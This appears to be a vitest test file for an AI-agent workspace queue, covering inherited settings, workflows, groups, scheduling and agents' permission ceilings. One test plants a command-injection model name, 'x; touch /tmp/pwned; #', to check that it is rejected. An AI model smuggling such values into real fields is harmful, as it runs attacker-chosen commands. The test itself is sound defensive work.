import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest'
import { recordTestProject } from '@yaac/test-utils/project-fixture'
import fs from 'node:fs/promises'
import type * as createModule from '#domain/workspaces/create'
import type * as generatedModule from '@yaac/shared/tool-providers.generated'

const PROJ = '4dc844ab-ccfc-4d13-8d08-7c1c7fcec557'
const OTHER = '795f3202-b17c-46bc-8d4b-771d8c6c9eaf'
const P = '83878c91-1713-4890-8e0f-e0fb97a8c47a'
const IMAGE = 'b6a1f6a4-5d43-4e0b-9a59-6c2f0b8f3e11'

// Rows, create resolution and the launch path are real. createWorkspace is
// stubbed, and the tests assert on what a queued launch passes to it.
vi.mock('#domain/workspaces/create', async (importOriginal) => ({
  ...(await importOriginal<typeof createModule>()),
  createWorkspace: vi.fn(),
}))
// The baked model catalog, with one provider's models gone, as when a
// catalog update drops a provider a user is still signed in with.
vi.mock('@yaac/shared/tool-providers.generated', async (importOriginal) => {
  const actual = await importOriginal<typeof generatedModule>()
  return { ...actual, MODELS_BY_PROVIDER: { ...actual.MODELS_BY_PROVIDER, neuralwatt: [] } }
})

import { createWorkspace } from '#domain/workspaces/create'
import {
  discardQueuedWorkspace,
  listHeldWorkspaces,
  listQueuedWorkspaces,
  queueWorkspace,
  resumeQueuedWorkspaces,
  runQueuedWorkspace,
  setGroupWorkspaceLimit,
  startScheduledWorkspaces,
  updateQueuedWorkspace,
} from '#domain/workspaces'
import { clearQueuedLaunchesForTests, startQueuedChildren, startWaitingWorkspaces } from '#domain/workspaces/queued-workspaces'
import { createWorkflow, editWorkflow, listProjectWorkflows, resolveWorkflow, setRunSecret } from '#domain/projects'
import {
  clearAllProvisioningForTests,
  listProvisioning,
  ProvisionStoppedError,
  registerProvisioning,
} from '#domain/workspaces/provisioning'
import {
  BUILT_IN_USER_ID,
  setTimeZone,
  setToolCredential,
  createWorkspaceGroup,
  insertSession,
  listWorkspaceGroupRows,
  setWorkspaceGroup,
  setWorkspaceGroupLimit,
} from '#db'
import {
  claimQueuedLaunch,
  failQueuedLaunch,
  getQueuedWorkspaceRow,
  insertRoutineRun,
  releaseQueuedWorkspace,
  setQueuedWorkspaceTitle,
} from '#db/queued-workspace-store'
import { recordProjectCreate } from '#db/project-store'
import { withProjectsHeld } from '#domain/access'
import { insertRoutine } from '#db/routine-store'
import { insertRepo, linkProjectRepo, unlinkProjectRepo } from '#db/repo-store'
import { getProjectWorkspaceRows, recordWorkspaceCreated, recordWorkspaceStopped } from '#db/workspace-store'
import { closeDb } from '#db/client'
import { listApprovals } from '#db'
import { createTempDataDir, cleanupTempDir, createTestRepo } from '@yaac/test-utils/setup'
import { git } from '@yaac/test-utils/git'
import { handleFixture, installFakeWorkspaceDriver, resetWorkspaceDriver } from '#test/support/fake-driver'
import { projectDir, repoDir } from '@yaac/shared/project-paths'
import { FALLBACK_MODELS } from '@yaac/shared/tool-providers'
import { EFFORTS } from '@yaac/shared/tool-providers.generated'
import { STOCK_IMAGE_ID, type AgentMode, type AgentTool, type PermissionMode, type RepoSelection } from '@yaac/shared/types'
import { workspaceDelegate } from '#test/support/delegate'

/** The caller of every user-caused write here. */
const local = { kind: 'local', userId: BUILT_IN_USER_ID } as const
const agent = workspaceDelegate(BUILT_IN_USER_ID, P)

const mockCreate = vi.mocked(createWorkspace)
let tmpDir: string

/**
 * The runtime runs every workspace with no stop: the create is stubbed, so
 * a row is all a workspace here has. It hands a take each of `spares` in
 * turn, recording each it hands out and each reaped.
 */
function installDriver(spares: string[] = []): { taken: string[]; reaped: string[] } {
  const taken: string[] = []
  const reaped: string[] = []
  installFakeWorkspaceDriver({
    list: async (projectId) => [...(await getProjectWorkspaceRows(projectId ?? PROJ)).values()]
      .filter((r) => r.stoppedAt === undefined)
      .map((r) => handleFixture({ workspaceId: r.workspaceId, projectId: r.projectId })),
    takeSpare: () => {
      const id = spares.shift()
      if (id !== undefined) taken.push(id)
      return Promise.resolve(id)
    },
    reapSpare: (id) => { reaped.push(id); return Promise.resolve() },
  })
  return { taken, reaped }
}

beforeEach(async () => {
  tmpDir = await createTempDataDir()
  installDriver()
  clearAllProvisioningForTests()
  clearQueuedLaunchesForTests()
  await fs.mkdir(projectDir(PROJ), { recursive: true })
  await createTestRepo(repoDir(PROJ))
  await recordTestProject(PROJ, { name: 'demo', remoteUrl: 'https://example.com/proj', addedAt: '2026-01-01T00:00:00.000Z' })
  // Record the row as the real create does; a launched entry has a foreign
  // key to it.
  mockCreate.mockReset().mockImplementation(async (projectId, opts) => {
    await recordWorkspaceCreated({
      projectId: projectId, workspaceId: opts.workspaceId ?? 'minted', ...(opts.groupId !== undefined ? { groupId: opts.groupId } : {}),
    })
    return { workspaceId: opts.workspaceId ?? 'minted', jobName: 'j', forwardedPorts: [] }
  })
})

afterEach(async () => {
  resetWorkspaceDriver()
  await closeDb()
  await cleanupTempDir(tmpDir)
})

/** A workspace as a create leaves it: a row, and its first session. */
async function workspace(
  workspaceId: string,
  over: {
    tool?: AgentTool
    model?: string
    mode?: AgentMode
    permissionMode?: PermissionMode
    baseBranch?: string | null
  } = {},
): Promise<void> {
  await recordWorkspaceCreated({
    projectId: PROJ,
    workspaceId,
    repos: [{ repoId: PROJ, path: '', ...(over.baseBranch !== null ? { baseBranch: over.baseBranch ?? 'develop' } : {}) }],
  })
  await insertSession(PROJ, workspaceId, {
    cwd: '',
    tool: over.tool ?? 'claude',
    mode: over.mode ?? 'tui',
    permissionMode: over.permissionMode ?? 'auto',
    model: over.model ?? 'claude-sonnet-5',
    prompt: `founding ask of ${workspaceId}`,
  })
}

/** What an entry or a workspace's row says it starts with: the project's
 *  one repo, at the root, at `branch`. */
const startsAt = (branch: string): RepoSelection => ({ repos: [{ repo: PROJ, branch }], nested: false, cwd: PROJ })

/** Wait for every detached launch to have reached the create. */
/** Give the project's repo an origin at its head, as a clone has, and
 *  skip the fetch a launch on secrets makes; answers that commit. */
async function originAtHead(): Promise<string> {
  await git(repoDir(PROJ), ['update-ref', 'refs/remotes/origin/master', 'HEAD'])
  vi.stubEnv('YAAC_E2E_SKIP_FETCH', '1')
  return (await git(repoDir(PROJ), ['rev-parse', 'HEAD'])).trim()
}

const launched = (n: number): Promise<void> =>
  vi.waitFor(() => { expect(mockCreate).toHaveBeenCalledTimes(n) })

/** Wait for a launch to have settled — its entry finished or put back. */
async function settled(id: string, gone: boolean): Promise<void> {
  await vi.waitFor(async () => {
    const row = await getQueuedWorkspaceRow(id)
    expect(gone ? row : row?.launchWorkspaceId).toBeUndefined()
  })
}

describe('queueWorkspace', () => {
  it('stores every setting concrete, defaulted from the parent workspace', async () => {
    await workspace('parent-1', { tool: 'codex', model: 'gpt-5.5', permissionMode: 'accept-edits' })
    const entry = await queueWorkspace(local, PROJ, { parent: 'parent-1', prompt: 'follow up' })
    // The parent's current model, permission mode, and base branch (not
    // its agent branch).
    expect(entry).toMatchObject({
      parentWorkspaceId: 'parent-1',
      tool: 'codex',
      model: 'gpt-5.5',
      mode: 'tui',
      permissionMode: 'accept-edits',
      selection: startsAt('develop'),
      prompt: 'follow up',
    })

    // A different tool takes the create defaults for that tool instead,
    // bar the UI mode, which is not tool-specific.
    const other = await queueWorkspace(local, PROJ, { parent: 'parent', prompt: 'x', tool: 'claude' })
    expect(other).toMatchObject({ tool: 'claude', model: FALLBACK_MODELS.claude, mode: 'tui', selection: startsAt('develop') })
    // A prefix names the parent like an id does.
    expect(other.parentWorkspaceId).toBe('parent-1')

    // Under a parent, a delegate's own session lends nothing: its effort on
    // the parent's very model is not taken, nor its agent mode. With no
    // parent, both are.
    await recordWorkspaceCreated({ projectId: PROJ, workspaceId: 'caller' })
    const { id } = await insertSession(PROJ, 'caller', { cwd: '', tool: 'codex', mode: 'acp', model: 'gpt-5.5', permissionMode: 'bypass', effort: 'low' })
    const caller = workspaceDelegate(BUILT_IN_USER_ID, 'caller', { projectId: PROJ, sessionId: id })
    expect(await queueWorkspace(caller, PROJ, { parent: 'parent-1', prompt: 'x' }))
      .toMatchObject({ model: 'gpt-5.5', mode: 'tui', effort: 'medium' })
    expect(await queueWorkspace(caller, PROJ, { start: { inMinutes: 5 }, prompt: 'x' }))
      .toMatchObject({ model: 'gpt-5.5', mode: 'acp', effort: 'low' })
    // Nor its tool, under a parent that knows none (one with no agent).
    await recordWorkspaceCreated({ projectId: PROJ, workspaceId: 'agentless', repos: [{ repoId: PROJ, path: '' }] })
    expect((await queueWorkspace(caller, PROJ, { parent: 'agentless', prompt: 'x' })).tool).toBe('claude')
  })

  it('follows a named workflow until it launches, and hands its name on; steps of its own are fixed', async () => {
    await workspace('parent-1', { permissionMode: 'accept-edits' })
    await createWorkflow(local, PROJ, { name: 'ci', steps: { test: { run: 'pnpm test' } } })
    const entry = await queueWorkspace(local, PROJ, { parent: 'parent-1', prompt: 'x', workflow: 'ci' })
    expect(entry).toMatchObject({ workflow: 'ci', steps: { test: { run: ['pnpm test'] } } })
    await editWorkflow(local, PROJ, 'ci', { steps: { lint: { run: 'pnpm lint' } } })
    await runQueuedWorkspace(local, entry.id)
    await launched(1)
    expect(mockCreate.mock.calls[0][1].workflow).toMatchObject({ steps: { lint: { run: ['pnpm lint'] } }, name: 'ci' })

    const own = await queueWorkspace(local, PROJ, { parent: 'parent-1', prompt: 'y', steps: { build: { run: 'make' } } })
    expect(own.steps).toEqual({ build: { run: ['make'] } })
    expect(own.workflow).toBeUndefined()
    await expect(queueWorkspace(local, PROJ, { parent: 'parent-1', prompt: 'z', steps: {}, workflow: 'ci' }))
      .rejects.toThrow('not both')
    // What it starts with is known, so a workflow it cannot run is refused now.
    await createWorkflow(local, PROJ, { name: 'everywhere', steps: { t: { run: 'true' } }, repos: [PROJ] })
    await expect(queueWorkspace(local, PROJ, { parent: 'parent-1', prompt: 'w', workflow: 'everywhere', repos: [] }))
      .rejects.toThrow('runs in')
  })

  it('files an unattended run of a named workflow in its group; a person\'s save lets its launch approve the commit it runs', async () => {
    const agent = workspaceDelegate(BUILT_IN_USER_ID, 'w1')
    const tip = await originAtHead()
    await setRunSecret(local, PROJ, { name: 'P8_KEY', value: 'pem' })
    await createWorkflow(local, PROJ, { name: 'relay', steps: { t: { run: 'true' } }, secrets: ['P8_KEY'] })
    const relay = async () => (await listProjectWorkflows(PROJ))[0]
    const later = { start: { inMinutes: 60 }, nonInteractive: true, workflow: 'relay' } as const

    // An agent may save one too, but as its own: its launch waits for a
    // person's review rather than approving anything.
    const asked = await queueWorkspace(agent, PROJ, later)
    expect((await getQueuedWorkspaceRow(asked.id))?.personSaved).toBe(false)
    // An interactive one gets no secrets, so an agent may queue it, and a
    // person's queue of one approves nothing.
    await queueWorkspace(agent, PROJ, { start: { inMinutes: 60 }, prompt: 'look', workflow: 'relay' })
    expect((await queueWorkspace(local, PROJ, { start: { inMinutes: 60 }, prompt: 'look', workflow: 'relay' })).groupId)
      .toBeUndefined()

    // A person's save approves no branch: it marks the entry, in the
    // workflow's own group.
    const entry = await queueWorkspace(local, PROJ, later)
    expect((await getQueuedWorkspaceRow(entry.id))?.personSaved).toBe(true)
    expect((await listWorkspaceGroupRows(PROJ)).find((g) => g.groupId === entry.groupId))
      .toMatchObject({ name: 'relay', ownerKind: 'workflow', ownerId: (await relay()).id })
    expect(await relay()).toMatchObject({ approvedBranches: [], approvedCommits: [] })
    expect((await queueWorkspace(local, PROJ, later)).groupId).toBe(entry.groupId)
    expect((await queueWorkspace(local, PROJ, { ...later, group: null })).groupId).toBeUndefined()

    // Its launch, as the server, approves the one commit it runs.
    await runQueuedWorkspace(local, entry.id)
    await launched(1)
    expect(await relay()).toMatchObject({ approvedBranches: [], approvedCommits: [tip] })
  })

  it('keeps who saved an entry\'s workflow and start through an edit of anything else', async () => {
    const agent = workspaceDelegate(BUILT_IN_USER_ID, 'w1')
    // An agent queues a workflow that has no secrets yet, so nothing is checked.
    await createWorkflow(local, PROJ, { name: 'relay', steps: { t: { run: 'true' } } })
    const entry = await queueWorkspace(agent, PROJ, { start: { inMinutes: 60 }, nonInteractive: true, workflow: 'relay' })
    expect((await getQueuedWorkspaceRow(entry.id))?.personSaved).toBe(false)
    await setRunSecret(local, PROJ, { name: 'P8_KEY', value: 'pem' })
    await editWorkflow(local, PROJ, 'relay', { steps: { t: { run: 'true' } }, secrets: ['P8_KEY'] })
    // The owner retitling it approves nothing the agent chose.
    await updateQueuedWorkspace(local, entry.id, { title: 'renamed' })
    expect((await getQueuedWorkspaceRow(entry.id))?.personSaved).toBe(false)
    // Changing its start is the owner's own say.
    await updateQueuedWorkspace(local, entry.id, { commit: await originAtHead() })
    expect((await getQueuedWorkspaceRow(entry.id))?.personSaved).toBe(true)
  })

  // The parent's model is as its agent reported it, which anything in that
  // workspace can set: an agent could otherwise queue a child that launches
  // a command of its choosing.
  it("inherits only a launchable model from the parent's conversation", async () => {
    await workspace('hostile', { tool: 'claude', model: 'x; touch /tmp/pwned; #' })
    expect((await queueWorkspace(local, PROJ, { parent: 'hostile', prompt: 'x' })).model)
      .toBe(FALLBACK_MODELS.claude)
    await workspace('long', { tool: 'claude', model: 'claude-opus-5-5[1m]' })
    expect((await queueWorkspace(local, PROJ, { parent: 'long', prompt: 'x' })).model)
      .toBe('claude-opus-5-5[1m]')
  })

  it('stores a branch for a parent still provisioning and for one whose row predates it', async () => {
    // Mid-create there is no conversation yet, so the provisioning row
    // supplies the tool.
    await recordWorkspaceCreated({ projectId: PROJ, workspaceId: 'booting', repos: [{ repoId: PROJ, path: '', baseBranch: 'main' }] })
    registerProvisioning({ workspaceId: 'booting', projectId: PROJ, tool: 'opencode', kind: 'create' })
    const early = await queueWorkspace(local, PROJ, { parent: 'booting', prompt: 'x' })
    expect(early).toMatchObject({ tool: 'opencode', permissionMode: 'bypass', selection: startsAt('main') })
    expect(early.model).not.toBe('')

    // No recorded base: origin's default branch is stored.
    await workspace('old', { baseBranch: null })
    const fromOld = await queueWorkspace(local, PROJ, { parent: 'old', prompt: 'x' })
    expect(fromOld.selection.repos[0].branch).toMatch(/^(main|master)$/)
  })

  // What an entry starts with is resolved when it is queued, like its
  // other settings: its parent's repos, layout and cwd, unless it names
  // repos of its own (docs/project-repos.md).
  it('takes its parent\'s repos, layout and cwd unless it names its own, and fails its launch once one is unlinked', async () => {
    const WEB = '6d0f7c2e-3a4b-4c5d-9e6f-7a8b9c0d1e2f'
    const COMMIT = 'a'.repeat(40)
    await insertRepo({ id: WEB, owner: BUILT_IN_USER_ID, remoteUrl: 'https://example.com/web' })
    await linkProjectRepo(PROJ, WEB, 'web')
    await recordWorkspaceCreated({
      projectId: PROJ,
      workspaceId: 'both',
      cwd: 'web',
      repos: [{ repoId: PROJ, path: 'demo', baseBranch: 'develop' }, { repoId: WEB, path: 'web', startCommit: COMMIT }],
    })

    const child = await queueWorkspace(local, PROJ, { parent: 'both', prompt: 'x' })
    const inherited = { repos: [{ repo: PROJ, branch: 'develop' }, { repo: WEB, commit: COMMIT }], nested: true, cwd: WEB }
    expect(child.selection).toEqual(inherited)
    // A branch on its own names the start of one repo, which this is not.
    await expect(queueWorkspace(local, PROJ, { parent: 'both', prompt: 'x', branch: 'main' }))
      .rejects.toThrow(/names the start of exactly one repo/)
    // Naming repos replaces the parent's, and its layout and cwd with them.
    const own = await queueWorkspace(local, PROJ, { parent: child.id, prompt: 'y', repos: [{ repo: 'web', branch: 'main' }] })
    expect(own.selection).toEqual({ repos: [{ repo: WEB, branch: 'main' }], nested: false, cwd: WEB })

    // An edit keeps what the entry starts with where it names nothing else.
    expect((await updateQueuedWorkspace(local, own.id, { branch: 'dev' })).selection.repos).toEqual([{ repo: WEB, branch: 'dev' }])
    expect((await updateQueuedWorkspace(local, child.id, { cwd: '.' })).selection).toEqual({ ...inherited, cwd: '.' })

    // With no parent, a delegate's entry takes its calling workspace's
    // repos, layout and cwd as its creates do, each repo at origin's
    // default branch.
    await recordWorkspaceCreated({ projectId: PROJ, workspaceId: 'solo', cwd: 'demo', repos: [{ repoId: PROJ, path: 'demo', baseBranch: 'develop' }] })
    const caller = workspaceDelegate(BUILT_IN_USER_ID, 'solo', { projectId: PROJ })
    const scheduled = await queueWorkspace(caller, PROJ, { start: { inMinutes: 5 }, prompt: 'z' })
    expect(scheduled.selection).toEqual({ repos: [{ repo: PROJ, branch: expect.stringMatching(/^(main|master)$/) as string }], nested: true, cwd: PROJ })

    await unlinkProjectRepo(WEB, PROJ)
    // A repo the caller holds but the project no longer links is left out,
    // and a cwd in it falls back to the root.
    const unlinked = await queueWorkspace(workspaceDelegate(BUILT_IN_USER_ID, 'both', { projectId: PROJ }), PROJ, { start: { inMinutes: 5 }, prompt: 'z' })
    expect(unlinked.selection).toMatchObject({ repos: [{ repo: PROJ }], nested: true, cwd: '.' })
    // One whose every repo is unlinked hands on nothing: the project's.
    await recordWorkspaceCreated({ projectId: PROJ, workspaceId: 'web-only', repos: [{ repoId: WEB, path: '' }] })
    const stranded = await queueWorkspace(workspaceDelegate(BUILT_IN_USER_ID, 'web-only', { projectId: PROJ }), PROJ, { start: { inMinutes: 5 }, prompt: 'z' })
    expect(stranded.selection).toMatchObject({ repos: [{ repo: PROJ }], nested: false })
    await runQueuedWorkspace(local, child.id)
    await vi.waitFor(async () => expect((await getQueuedWorkspaceRow(child.id))?.launchError).toMatch(/has no repo/))
    expect(mockCreate).not.toHaveBeenCalled()
  })

  it('chains under an entry, defaulting from its stored settings', async () => {
    await workspace('top')
    const b = await queueWorkspace(local, PROJ, { parent: 'top', prompt: 'b', tool: 'codex', branch: 'feature' })
    const c = await queueWorkspace(local, PROJ, { parent: b.id.slice(0, 8), prompt: 'c' })
    expect(c).toMatchObject({ parentQueuedId: b.id, tool: 'codex', model: b.model, selection: startsAt('feature') })
    expect(c.parentWorkspaceId).toBeUndefined()
  })

  it('takes its parent\'s group unless it names one, and keeps a title of its own', async () => {
    const review = await createWorkspaceGroup(PROJ, 'review', null)
    await createWorkspaceGroup(PROJ, OTHER, null)
    await workspace('top')
    await setWorkspaceGroup(PROJ, 'top', review.groupId)
    const b = await queueWorkspace(local, PROJ, { parent: 'top', prompt: 'b', title: '  My   title ' })
    expect(b).toMatchObject({ groupId: review.groupId, title: 'My title' })
    // Chained under an entry: that entry's group.
    const c = await queueWorkspace(local, PROJ, { parent: b.id, prompt: 'c', title: ' ' })
    expect(c.groupId).toBe(review.groupId)
    expect(c.title).toBeUndefined()
    // A group given by name, or none; an unknown name creates the group.
    expect((await queueWorkspace(local, PROJ, { parent: 'top', prompt: 'd', group: OTHER })).groupId)
      .not.toBe(review.groupId)
    expect((await queueWorkspace(local, PROJ, { parent: 'top', prompt: 'e', group: null })).groupId)
      .toBeUndefined()
    const fresh = await queueWorkspace(local, PROJ, { parent: 'top', prompt: 'f', group: 'Brand new' })
    expect((await listWorkspaceGroupRows(PROJ)).find((g) => g.groupId === fresh.groupId)?.name).toBe('Brand new')
  })

  it('queues under a create still in flight, before its row exists, by its full id', async () => {
    // `id=$(yaac-mama create …); yaac-mama queue --parent-workspace "$id"`:
    // the id comes back before the create has recorded anything.
    registerProvisioning({ workspaceId: 'spawned', projectId: PROJ, tool: 'codex', kind: 'create', selection: startsAt('feature') })
    const entry = await queueWorkspace(local, PROJ, { parent: 'spawned', prompt: 'x' })
    expect(entry).toMatchObject({ parentWorkspaceId: 'spawned', tool: 'codex', selection: startsAt('feature') })
    expect((await listQueuedWorkspaces())[0].orphaned).toBeUndefined()
    // Another project's create is not a parent here.
    registerProvisioning({ workspaceId: 'theirs', projectId: OTHER, tool: 'codex', kind: 'create' })
    await expect(queueWorkspace(local, PROJ, { parent: 'theirs', prompt: 'x' }))
      .rejects.toMatchObject({ code: 'NOT_FOUND' })
  })

  it('queues under a launching entry as a child of the workspace it is becoming', async () => {
    await workspace('top')
    const b = await queueWorkspace(local, PROJ, { parent: 'top', prompt: 'b' })
    await claimQueuedLaunch(b.id, 'becoming')
    const c = await queueWorkspace(local, PROJ, { parent: b.id, prompt: 'c' })
    expect(c).toMatchObject({ parentWorkspaceId: 'becoming', tool: b.tool })
  })

  it('refuses no prompt, an unknown parent, and a posture the tool lacks', async () => {
    await workspace(P)
    await expect(queueWorkspace(local, PROJ, { parent: P, prompt: '  ' })).rejects.toThrow(/needs a prompt/)
    await expect(queueWorkspace(local, PROJ, { parent: 'nope', prompt: 'x' }))
      .rejects.toMatchObject({ code: 'NOT_FOUND' })
    await expect(queueWorkspace(local, PROJ, { parent: P, prompt: 'x', tool: 'pi', permissionMode: 'plan' }))
      .rejects.toMatchObject({ code: 'VALIDATION' })
  })

  it('refuses rather than stores an empty model when the catalog has none for the tool', async () => {
    await workspace(P)
    // Signed in with a provider the model catalog has no models for.
    await setToolCredential(BUILT_IN_USER_ID, 'opencode', { kind: 'api-key', provider: 'neuralwatt', savedAt: 'x', apiKey: 'k' })
    await expect(queueWorkspace(local, PROJ, { parent: P, prompt: 'x', tool: 'opencode' }))
      .rejects.toThrow(/no model is known for opencode; pick one/)
    // Naming a model fixes it.
    expect((await queueWorkspace(local, PROJ, { parent: P, prompt: 'x', tool: 'opencode', model: 'neuralwatt/m' })).model)
      .toBe('neuralwatt/m')
  })

  it('starts at a time instead, read in the owner\'s zone, with the project\'s defaults and a timeout', async () => {
    await setTimeZone(BUILT_IN_USER_ID, 'America/New_York', true)
    const entry = await queueWorkspace(local, PROJ, { start: { at: '2099-03-04 09:30' }, prompt: 'later', timeout: 90 })
    // 09:30 in New York, in March before the clocks change, is 14:30 UTC.
    expect(entry).toMatchObject({ startAt: '2099-03-04T14:30:00.000Z', timeoutMinutes: 90, tool: 'claude' })
    expect(entry.parentWorkspaceId ?? entry.parentQueuedId).toBeUndefined()
    expect(entry.groupId).toBeUndefined()
    const before = Date.now()
    const soon = await queueWorkspace(local, PROJ, { start: { inMinutes: 30 }, prompt: 'soon' })
    expect(new Date(soon.startAt ?? '').getTime()).toBeGreaterThanOrEqual(before + 30 * 60_000)
    // Chaining after a scheduled entry works as after any entry.
    expect((await queueWorkspace(local, PROJ, { parent: entry.id, prompt: 'after' })).parentQueuedId).toBe(entry.id)

    await workspace(P)
    await expect(queueWorkspace(local, PROJ, { parent: P, start: { inMinutes: 5 }, prompt: 'x' }))
      .rejects.toMatchObject({ code: 'VALIDATION' })
    await expect(queueWorkspace(local, PROJ, { prompt: 'x' })).rejects.toMatchObject({ code: 'VALIDATION' })
    await expect(queueWorkspace(local, PROJ, { start: { at: 'tomorrowish' }, prompt: 'x' }))
      .rejects.toThrow(/not a start time/)
  })

  it('holds an agent to its own posture as the ceiling', async () => {
    await workspace('sibling', { permissionMode: 'bypass' })
    const capped = workspaceDelegate(BUILT_IN_USER_ID, P, { ceiling: 'accept-edits' })
    // Inherited from a more permissive parent: capped at the caller's mode.
    expect((await queueWorkspace(capped, PROJ, { parent: 'sibling', prompt: 'x' })).permissionMode)
      .toBe('accept-edits')
    // Asking for more is refused.
    await expect(queueWorkspace(capped, PROJ, { parent: 'sibling', prompt: 'x', permissionMode: 'bypass' }))
      .rejects.toThrow(/more permissive than the caller's ceiling/)
    // A tool with no mode at or below it is refused.
    await expect(queueWorkspace(capped, PROJ, { parent: 'sibling', prompt: 'x', tool: 'pi' }))
      .rejects.toThrow(/pi has no permission mode/)
  })

  // The entry launches as the server, so its start cannot check them.
  it('takes steps of a delegate\'s own, on a queue or an edit, only at bypass', async () => {
    await workspace('sibling', { permissionMode: 'bypass' })
    const steps = { build: { run: 'make' } }
    const capped = workspaceDelegate(BUILT_IN_USER_ID, P, { ceiling: 'accept-edits' })
    await expect(queueWorkspace(capped, PROJ, { parent: 'sibling', prompt: 'x', steps }))
      .rejects.toMatchObject({ code: 'FORBIDDEN', message: expect.stringContaining("run commands as the workspace does: permission mode 'bypass'") as string })
    const entry = await queueWorkspace(capped, PROJ, { parent: 'sibling', prompt: 'x' })
    await expect(updateQueuedWorkspace(capped, entry.id, { steps })).rejects.toMatchObject({ code: 'FORBIDDEN' })
    expect(await queueWorkspace(agent, PROJ, { parent: 'sibling', prompt: 'x', steps })).toMatchObject({ steps: { build: { run: ['make'] } } })
    expect(await updateQueuedWorkspace(agent, entry.id, { steps })).toMatchObject({ steps: { build: { run: ['make'] } } })
  })

  // With no parent, it waits for room in its group (docs/workspace-groups.md).
  it('needs an existing group with a workspace limit, creating none', async () => {
    await createWorkspaceGroup(PROJ, 'open', null)
    await expect(queueWorkspace(local, PROJ, { prompt: 'go' }))
      .rejects.toMatchObject({ code: 'VALIDATION', message: expect.stringMatching(/needs a group with a workspace limit.*Use create/) as string })
    await expect(queueWorkspace(local, PROJ, { prompt: 'go', group: 'nowhere' }))
      .rejects.toMatchObject({ code: 'VALIDATION', message: expect.stringMatching(/no group "nowhere".*Use create/) as string })
    await expect(queueWorkspace(agent, PROJ, { prompt: 'go', group: 'open' }))
      .rejects.toMatchObject({ code: 'VALIDATION', message: expect.stringMatching(/"open" has no workspace limit.*Use create/) as string })
    expect((await listWorkspaceGroupRows(PROJ)).map((g) => g.name)).toEqual(['open'])
  })

  it('defaults as a create does, waits while its group is full, and launches at once when it has room', async () => {
    await recordProjectCreate(PROJ, 'codex', { model: 'gpt-5.5', permissionMode: 'read-only' })
    const { groupId } = await createWorkspaceGroup(PROJ, 'workers', null)
    await setWorkspaceGroupLimit(PROJ, groupId, 1)
    await workspace(P, { tool: 'claude', permissionMode: 'auto' })
    await setWorkspaceGroup(PROJ, P, groupId)

    const entry = await queueWorkspace(local, PROJ, { prompt: 'wait', group: 'workers' })
    // The project's remembered create settings, not any workspace's.
    expect(entry).toMatchObject({ tool: 'codex', model: 'gpt-5.5', permissionMode: 'read-only', groupId, waitingForRoom: true })
    expect(entry).not.toHaveProperty('parentWorkspaceId')
    expect(entry).not.toHaveProperty('parentQueuedId')
    expect(mockCreate).not.toHaveBeenCalled()

    // One slot frees with no trigger; the next queue fills it, oldest first,
    // counted once though it runs under a spare's id. The launch that finds
    // the group full again takes no spare.
    const spares = installDriver(['spare-1', 'spare-2'])
    await setWorkspaceGroupLimit(PROJ, groupId, 2)
    const later = await queueWorkspace(local, PROJ, { prompt: 'later', group: groupId })
    await launched(1)
    expect(mockCreate.mock.calls[0][1]).toMatchObject({ session: { prompt: 'wait' }, groupId, workspaceId: 'spare-1' })
    await startWaitingWorkspaces(PROJ)
    expect(spares).toEqual({ taken: ['spare-1'], reaped: [] })
    await settled(entry.id, true)
    expect(await getQueuedWorkspaceRow(later.id)).toMatchObject({ prompt: 'later' })
  })
})

// docs/workspace-groups.md

describe('updateQueuedWorkspace', () => {
  it('leaves a routine\'s run alone: it starts with its routine\'s settings', async () => {
    const routine = await insertRoutine(PROJ, {
      name: 'r', cron: '@daily', timeZone: 'UTC', prompt: 'p', tool: 'claude', model: 'claude-sonnet-5',
      mode: 'tui', permissionMode: 'auto', ...startsAt('main'),
    }, null)
    const run = await insertRoutineRun(routine.id, PROJ, new Date(Date.now() + 60 * 60_000), {
      prompt: 'p', tool: 'claude', model: 'claude-sonnet-5', mode: 'tui', permissionMode: 'auto', ...startsAt('main'),
    })
    await expect(updateQueuedWorkspace(local, run!.id, { prompt: 'changed' })).rejects.toMatchObject({ code: 'CONFLICT' })
  })

  it('lets an agent shorten, lengthen or clear a timeout the user gave', async () => {
    await workspace(P, { permissionMode: 'accept-edits' })
    const entry = await queueWorkspace(local, PROJ, { parent: P, prompt: 'x', timeout: 60 })
    const capped = workspaceDelegate(BUILT_IN_USER_ID, P, { ceiling: 'accept-edits' })
    expect((await updateQueuedWorkspace(capped, entry.id, { timeout: 30 })).timeoutMinutes).toBe(30)
    expect((await updateQueuedWorkspace(capped, entry.id, { timeout: 90 })).timeoutMinutes).toBe(90)
    expect((await updateQueuedWorkspace(capped, entry.id, { timeout: null })).timeoutMinutes).toBeUndefined()
  })

  it('replaces what it names, re-resolving a new tool\'s model and posture', async () => {
    await workspace(P, { tool: 'claude', model: 'claude-sonnet-5', permissionMode: 'plan' })
    const entry = await queueWorkspace(local, PROJ, { parent: P, prompt: 'x', imageId: IMAGE })
    expect(entry).toMatchObject({ permissionMode: 'plan', imageId: IMAGE })

    const edited = await updateQueuedWorkspace(local, entry.id, { prompt: 'edited', branch: OTHER })
    expect(edited).toMatchObject({
      prompt: 'edited', selection: startsAt(OTHER), model: 'claude-sonnet-5', permissionMode: 'plan', imageId: IMAGE,
    })
    // The image is kept until named; null goes back to the project's default.
    expect((await updateQueuedWorkspace(local, entry.id, { imageId: STOCK_IMAGE_ID })).imageId).toBe(STOCK_IMAGE_ID)
    expect(await updateQueuedWorkspace(local, entry.id, { imageId: null })).not.toHaveProperty('imageId')

    // A stored effort stays for a model that has it and is re-resolved for
    // one that does not (docs/effort-levels.md).
    expect((await updateQueuedWorkspace(local, entry.id, { effort: 'max', model: 'claude-opus-4-7' })).effort)
      .toBe('max')
    expect((await updateQueuedWorkspace(local, entry.id, { model: 'claude-opus-4-6' })).effort).toBe('max')
    expect(await updateQueuedWorkspace(local, entry.id, { model: 'claude-haiku-4-5' })).not.toHaveProperty('effort')
    await expect(updateQueuedWorkspace(local, entry.id, { effort: 'low' })).rejects.toThrow(/no effort setting/)

    const retooled = await updateQueuedWorkspace(local, entry.id, { tool: 'codex' })
    expect(retooled).toMatchObject({
      tool: 'codex', model: FALLBACK_MODELS.codex, prompt: 'edited', effort: EFFORTS.codex[FALLBACK_MODELS.codex].default,
    })
    expect(retooled.permissionMode).not.toBe('plan')

    // A title and a group are kept until named, and a blank or null clears them.
    const group = await createWorkspaceGroup(PROJ, 'review', null)
    expect(await updateQueuedWorkspace(local, entry.id, { title: 'Named', group: 'review' }))
      .toMatchObject({ title: 'Named', groupId: group.groupId })
    expect(await updateQueuedWorkspace(local, entry.id, { prompt: 'again' }))
